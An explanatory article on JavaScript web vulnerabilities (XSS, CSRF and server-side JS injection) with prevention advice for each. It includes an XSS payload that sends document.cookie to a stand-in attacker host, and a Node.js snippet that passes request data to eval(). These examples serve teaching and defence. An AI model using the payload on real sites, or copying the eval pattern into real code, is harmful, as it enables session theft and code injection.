**Security Vulnerabilities With JavaScript**

**Cross-Site Scripting (XSS)**

Problem:

XSS issues occur when an application takes unreliable data and pass it to the browser without apt validation. This allows attacker to run malicious scripts in the browser of the host. With manipulation of JS and HTML scripts, hackers can easily execute malicious scripts. Execution of malicious scripts, also referred to as malicious payloads, uses unsuspecting user’s web browser which results in script embedded on a web page they are visiting. 

XSS attacks have the potential to cause serious hazard to company and its accounts. This may result in identity and data theft. Execution of XSS attacks, can cause spreading of viruses throughout company network, accessing clipboard data, browsing histories and even gain remote control of browsers which causes other vulnerabilities and XSS attacks. DOM-based XSS is considered as more serious threat as compared to XSS attacks since such scripting can’t be filtered through a web app firewall.

**Example attack:**

Below mentioned HTML code can be used by hacker for utilizing malicious data. This code can be used without validation or escaping:

`(String) page += ”`
`<input name=’myaccountname’`
`type=’TEXT’ value='” +`
`request.getParameter(“FF”) + “‘>”;`

`The eve-dropper changes the ‘FF’ parameter in their browser to:`
`<script>document.location=`
`‘http://www.hacker.com/`
`cgi-bin`
`/cookie.cgi?param=’`
`+document.cookie</script>’.`


This code will allow transferring of victim’s session ID to hacker’s site and therefore it can be misused as hackers gain access to it.

**Prevention:**

For getting rid of JavaScript security concerns related to DOM-based XSS,

- It is always suggested to avoid using sources
- Avoid using sinks whenever possible
- If both the above are unavoidable, perform white-list based filtering on sources.
- Additionally, perform proper encoding before sending data to a sink.

 **Cross-Site Request Forgery (CSRF)**

Problem:

Cross-Site Request Forgery allows logging into victim’s browser to make a forged HTTP request.

Also, it allows victim’s session cookie (along with other automatically included access information) available to a vulnerable-web-application. This gives the hacker the permission to force the victim’s browser to generate requests. The attack disguises itself as a legal request coming from the victim’s end. 

**Prevention:**

- Use of unique token inside hidden field or URL.
- Referrer Header or Origin must be verified.
- Incorporating captcha.

** Server-side JavaScript Injection (SSJI)**

Problem:
 SSJI is among one of the most crippling web application vulnerabilities on the web today.

Some more info on SSJI :

https://media.blackhat.com/bh-us-11/Sullivan/BH_US_11_Sullivan_Server_Side_WP.pdf


**Example as attack scenario**:

`var http = require('http');`
`http.createServer(function (request, response) {`
  `if (request.method === 'POST') {`
    `var data = '';`
    `request.addListener('data', function(chunk) { data += chunk; });`
    `request.addListener('end', function() {`
      `var bankData = eval("(" + data + ")");`
      `bankQuery(bankData.balance);`

**To prevent server-side js injection attacks:**

Validate user inputs on server side before processing
Do not use eval()function to parse user inputs. Avoid using other commands with similar effect, such as setTimeOut(), setInterval(), and Function().
For parsing JSON input, instead of using eval(), use a safer alternative such as JSON.parse(). For type conversions use type related parseXXX()methods.
Include "use strict"at the beginning of a function, which enables strict mode within the enclosing function scope.

**More useful information on SSJI.**

_https://ckarande.gitbooks.io/owasp-nodegoat-tutorial/content/tutorial/a1_-_server_side_js_injection.html_
